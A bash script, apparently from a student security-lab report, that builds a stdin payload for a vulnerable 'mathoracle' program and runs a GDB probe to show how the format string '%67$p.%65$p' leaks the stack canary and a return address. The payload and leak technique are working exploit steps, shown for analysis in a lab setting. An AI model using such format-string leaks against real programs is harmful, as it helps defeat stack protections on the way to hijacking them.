#!/usr/bin/env bash
# Task 1, Q1-Q3: rebuild the stdin script /tmp/t1in.bin and re-run the GDB
# probe used in Figure 2 (the leak of the canary and of main+0x4e).
#
# Run from task1_secureAI_mathoracle/, where ./mathoracle was built with -g:
#
#   gcc -g -w -o mathoracle mathoracle.c
#   bash ../Report/capture_gdb_probe.sh
#
# The stdin script has to be a *file*: read(0, user.name, 0x20) is a single
# read() syscall, so it swallows 32 bytes at once (16 name + 4 balance +
# 12 bytes of stack gap) and leaves the format string for feedback()'s
# read(0, fb, 120).  Typing the same bytes on a terminal cannot work: the tty
# is line buffered, so the trailing '\n' lands in the first byte of balance
# and balance becomes 10 instead of 0.
set -u

IN=/tmp/t1in.bin

python3 - "$IN" <<'PY'
import sys
blob  = b"A" * 16            # user.name[16]        (rbp-0x1b0)
blob += b"\x00" * 4          # user.balance = 0     (rbp-0x1a0)
blob += b"\x00" * 12         # stack gap            (rbp-0x19c..rbp-0x191)
blob += b"%67$p.%65$p\n"     # feedback()'s fmt str (rbp-0x190)
open(sys.argv[1], "wb").write(blob)
print("$ xxd %s          # %d bytes" % (sys.argv[1], len(blob)))
PY
xxd "$IN"
echo

gdb -q -batch \
  -ex 'set pagination off' \
  -ex 'break *feedback+0x5f' \
  -ex "run < $IN" \
  -ex 'echo canary lives in the TLS at fs_base+0x28:\n' \
  -ex 'x/gx $fs_base+0x28' \
  -ex 'echo now step into printf so that rsp points at its return address:\n' \
  -ex 'si' \
  -ex 'echo stack slot that the 65th argument reads:\n' \
  -ex 'x/gx $rsp+60*8' \
  -ex 'echo stack slot that the 67th argument reads:\n' \
  -ex 'x/gx $rsp+62*8' \
  -ex 'set $ret = *(unsigned long *)($rsp+62*8)' \
  -ex 'x/2i $ret-5' \
  -ex 'continue' \
  ./mathoracle 2>&1 | sed -e 's/[[:space:]]*$//'
